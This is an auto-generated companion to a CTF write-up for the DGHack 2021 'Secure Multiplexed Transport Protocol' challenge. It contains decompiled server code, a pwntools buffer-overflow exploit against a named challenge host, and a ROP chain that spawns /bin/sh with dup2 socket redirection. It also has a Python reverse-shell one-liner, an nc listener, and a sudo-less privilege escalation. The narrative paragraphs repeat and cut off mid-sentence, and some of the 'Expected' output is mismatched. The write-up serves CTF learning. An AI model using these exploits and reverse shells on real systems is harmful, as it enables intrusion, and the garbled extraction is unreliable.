# Secure Multiplexed Transport Protocol

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9E76EABD092F7A5A`
> Repository: apoirrier/CTFs-writeups
> Original path: DGHack2021/Exploit/SMTP.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/DGHack2021/Exploit/SMTP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** DGHack 2021
**Difficulty:** 

## Description

We are given the binary running on the server. Let's disassemble it with Ghidra. The main function just calls serve_forever described below: This function initialises a listening socket and an empty array of clients in the start_server function. If some client connects (so the program leaves check_socket), the connection is accepted and a child spawn in the spawn_child function. The child after the fork executes the following child_fun function: So the program drops privileges, an alarm is set up to close the connection after 10 seconds and the respond function takes over. All important information will be in the handle_smtp function. I already renamed variables for an easier reading. The st

## Concept

Reproduce the documented solution for Secure Multiplexed Transport Protocol and recover the flag.

## Objective

Reproduce the documented solution for Secure Multiplexed Transport Protocol and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 6/7 snippets parsed; none executed.

## Indicators

- Understanding the binary
- Understanding the binary (command 2)
- Understanding the binary (command 3)
- Exploiting the vulnerability

## Tools

netcat, socat, python, pwntools, gdb, file, ghidra

## Phases

### analysis: Understanding the binary

We are given the binary running on the server. Let's disassemble it with Ghidra. The main function just calls serve_forever described below: This function initialises a listening socket and an empty array of clients in the start_server function. If some client connects (so the program leaves check_socket), the connection is accepted and a child spawn in the spawn_child function. The child after the fork executes the following child_fun function: So the program drops privileges, an alarm is set u

```c
void serve_forever(void)
{
  int *piVar1;
  int iVar2;
  socklen_t local_2c;
  sockaddr local_28;
  int local_18;
  int local_14;
  int local_10;
  
  clients = mmap((void *)0x0,12000,3,0x21,-1,0);
  local_10 = 0;
  printf("Server started %s0.0.0.0:%d%s\n",&DAT_080ac145,0x115c,&DAT_080ac140);
  for (local_14 = 0; local_14 < 1000; local_14 = local_14 + 1) {
    *(undefined4 *)((int)clients + local_14 * 0xc + 8) = 0xffffffff;
  }
  start_server(0x115c);
  signal(0x11,(__sighandler_t)0x1);
  do {
    check_sockets();
    local_2c = 0x10;
    piVar1 = (int *)((int)clients + local_10 * 0xc);
    iVar2 = accept(listenfd,&local_28,&local_2c);
    *piVar1 = iVar2;
    if (*(int *)(local_10 * 0xc + (int)clients) < 0) {
      perror("accept() error");
    }
    else {
      puts("Client connected");
      client_slot_id = local_10;
      local_18 = spawn_child();
      if (local_18 == -1) {
        close(*(int *)(local_10 * 0xc + (int)clients));
        *(undefined4 *)((int)clients + local_10 * 0xc + 8) = 0xffffffff;
        perror("spawn_child() error");
      }
    }
    local_10 = 0;
    while (*(int *)((int)clients + local_10 * 0xc + 8) != -1) {
      local_10 = (local_10 + 1) % 1000;
    }
  } while( true );
}
```

### analysis: Understanding the binary (command 2)

We are given the binary running on the server. Let's disassemble it with Ghidra. The main function just calls serve_forever described below: This function initialises a listening socket and an empty array of clients in the start_server function. If some client connects (so the program leaves check_socket), the connection is accepted and a child spawn in the spawn_child function. The child after the fork executes the following child_fun function: So the program drops privileges, an alarm is set u

```c
__pid_t spawn_child(void)
{
  __pid_t _Var1;
  
  _Var1 = fork();
  if (_Var1 == 0) {
    child_fun(0);
                    /* WARNING: Subroutine does not return */
    exit(0);
  }
  return _Var1;
}
```

### analysis: Understanding the binary (command 3)

We are given the binary running on the server. Let's disassemble it with Ghidra. The main function just calls serve_forever described below: This function initialises a listening socket and an empty array of clients in the start_server function. If some client connects (so the program leaves check_socket), the connection is accepted and a child spawn in the spawn_child function. The child after the fork executes the following child_fun function: So the program drops privileges, an alarm is set u

```c
void child_fun(void)
{
  int iVar1;
  __pid_t _Var2;
  
  iVar1 = drop_privileges();
  if (iVar1 != 0) {
                    /* WARNING: Subroutine does not return */
    exit(0);
  }
  alarm(10);
  signal(0xe,catch_alarm);
  *(undefined4 *)(client_slot_id * 0xc + clients + 8) = 1;
  iVar1 = clients + client_slot_id * 0xc;
  _Var2 = getpid();
  *(__pid_t *)(iVar1 + 4) = _Var2;
  respond();
                    /* WARNING: Subroutine does not return */
  exit(0);
}
```

### exploitation: Exploiting the vulnerability

The vulnerability to exploit here is a buffer overflow. Indeed, we can fill the auStack1036 with arbitrary data, and no bound check is performed thus we can overflow it. In order to test locally, I have used gdb and typed in the following instructions to be able to debug the child after fork: There are several nice features for our exploit: PIE is disabled, so we can very easily craft ROP chains; the executable has a lot of already included library functions so no return to lib will be necessary

```python
def execute_rop(ropchain):
    p = b'a' * 1000
    p += b'pos0'
    p += b'lenr'
    p += p32(0) # receive data => end
    p += p32(0) # len data recv
    p += b"iiii"
    p += p32(0) # stage
    p += b"aaaabbbbcccc" # padding

    sh = remote("smtp-666mww.inst.malicecyber.com", 4444)
    print(sh.recvuntil(b"220 smtp.dghack.fr SMTP Ready\r\n").decode())
    print(send_and_receive(b"HELO"))
    print(send_and_receive(b"MAIL FROM: "))
    print(send_and_receive(b"RCPT TO: "))
    print(send_and_receive(b"DATA"))
    sh.send(p + ropchain + b"\r\n")
    print(send_and_receive(b"QUIT"))
    sh.interactive()
```

**Expected:** set follow-fork-mode child
set detach-on-fork off

### analysis: Building the ROP chain

I am using ROPGadget to get a list of all gadgets I can use. My first try has been to launch a shell on the server: This is a basic execv shellcode. It's working: a bash shell is opened server side. However I don't have access to this shell remotely as my socket connection does not go to this process (and the process uses the normal stdin and stdout streams). From browsing on the web, I understood that I need to first redirect the stdin and stdout streams to my socket. This can be performed usin

```python
def write_what_where(what, where):
    p = b""
    p += p32(0x08061d36) # pop edx ; ret
    p += p32(where)
    p += p32(0x080a8f36) # pop eax ; ret
    p += what
    p += p32(0x0808b17d) # mov dword ptr [edx], eax ; ret
    return p

BASE = 0x080d50c0

def binbash():
    p = b""
    p += write_what_where(b'/bin', BASE)
    p += write_what_where(b'//sh', BASE + 4)
    p += write_what_where(p32(0), BASE + 8)

    p += p32(0x08061d5d) # pop ecx ; pop ebx ; ret
    p += p32(BASE+8) # @ .data + 8
    p += p32(BASE) # padding without overwrite ebx
    p += p32(0x08061d36) # pop edx ; ret
    p += p32(BASE+8) # @ .data + 8
    p += p32(0x080a8f36) # pop eax ; ret
    p += p32(11)
    p += p32(0x804e54f) # int 0x80
    return p
```

### analysis: Building the ROP chain (command 2)

I am using ROPGadget to get a list of all gadgets I can use. My first try has been to launch a shell on the server: This is a basic execv shellcode. It's working: a bash shell is opened server side. However I don't have access to this shell remotely as my socket connection does not go to this process (and the process uses the normal stdin and stdout streams). From browsing on the web, I understood that I need to first redirect the stdin and stdout streams to my socket. This can be performed usin

```python
def dup2_known(oldfd, newfd):
    p = b""
    p += p32(0x08061d5d) # pop ecx ; pop ebx ; ret
    p += p32(newfd)
    p += p32(oldfd)
    p += p32(0x080a8f36) # pop eax ; ret
    p += p32(63)
    p += p32(0x804e54f) # int 0x80 ; mov ebx, edx ; ret
    return p
```

### analysis: Building the ROP chain (command 3)

I am using ROPGadget to get a list of all gadgets I can use. My first try has been to launch a shell on the server: This is a basic execv shellcode. It's working: a bash shell is opened server side. However I don't have access to this shell remotely as my socket connection does not go to this process (and the process uses the normal stdin and stdout streams). From browsing on the web, I understood that I need to first redirect the stdin and stdout streams to my socket. This can be performed usin

```python
KNOWN_FD = 9 # Change this value if not working
ropchain = b""
ropchain += dup2_known(KNOWN_FD, 0)
ropchain += dup2_known(KNOWN_FD, 1)
ropchain += dup2_known(KNOWN_FD, 2)
ropchain += binbash()

execute_rop(ropchain)
```

### privilege_escalation: Privilege escalation

Now that I have access to the server, I tried to look for the flag. I can read /etc/passwd but that is the only thing I can read, so I guess I will need to become dev to get the flag (dev is the only directory in /home, and becoming root is for the next challenge). Hopefully, someone was gracious enough to let us execute less as dev: By searching less and privilege escalation, I saw that it is possible to launch vim with less by typing v, then from vim we can launch a shell using !/bin/sh. Probl

```bash
sudo -l
Matching Defaults entries for smtp on dga01:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User smtp may run the following commands on dga01:
    (dev) NOPASSWD: /usr/bin/less
```

### privilege_escalation: Privilege escalation (command 2)

Now that I have access to the server, I tried to look for the flag. I can read /etc/passwd but that is the only thing I can read, so I guess I will need to become dev to get the flag (dev is the only directory in /home, and becoming root is for the next challenge). Hopefully, someone was gracious enough to let us execute less as dev: By searching less and privilege escalation, I saw that it is possible to launch vim with less by typing v, then from vim we can launch a shell using !/bin/sh. Probl

```bash
export RHOST="";export RPORT=5555;python3 -c 'import socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")'
```

### privilege_escalation: Privilege escalation (command 3)

Now that I have access to the server, I tried to look for the flag. I can read /etc/passwd but that is the only thing I can read, so I guess I will need to become dev to get the flag (dev is the only directory in /home, and becoming root is for the next challenge). Hopefully, someone was gracious enough to let us execute less as dev: By searching less and privilege escalation, I saw that it is possible to launch vim with less by typing v, then from vim we can launch a shell using !/bin/sh. Probl

```bash
nc -lvp 5555
```

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `DGHack2021/Exploit/SMTP.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/DGHack2021/Exploit/SMTP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
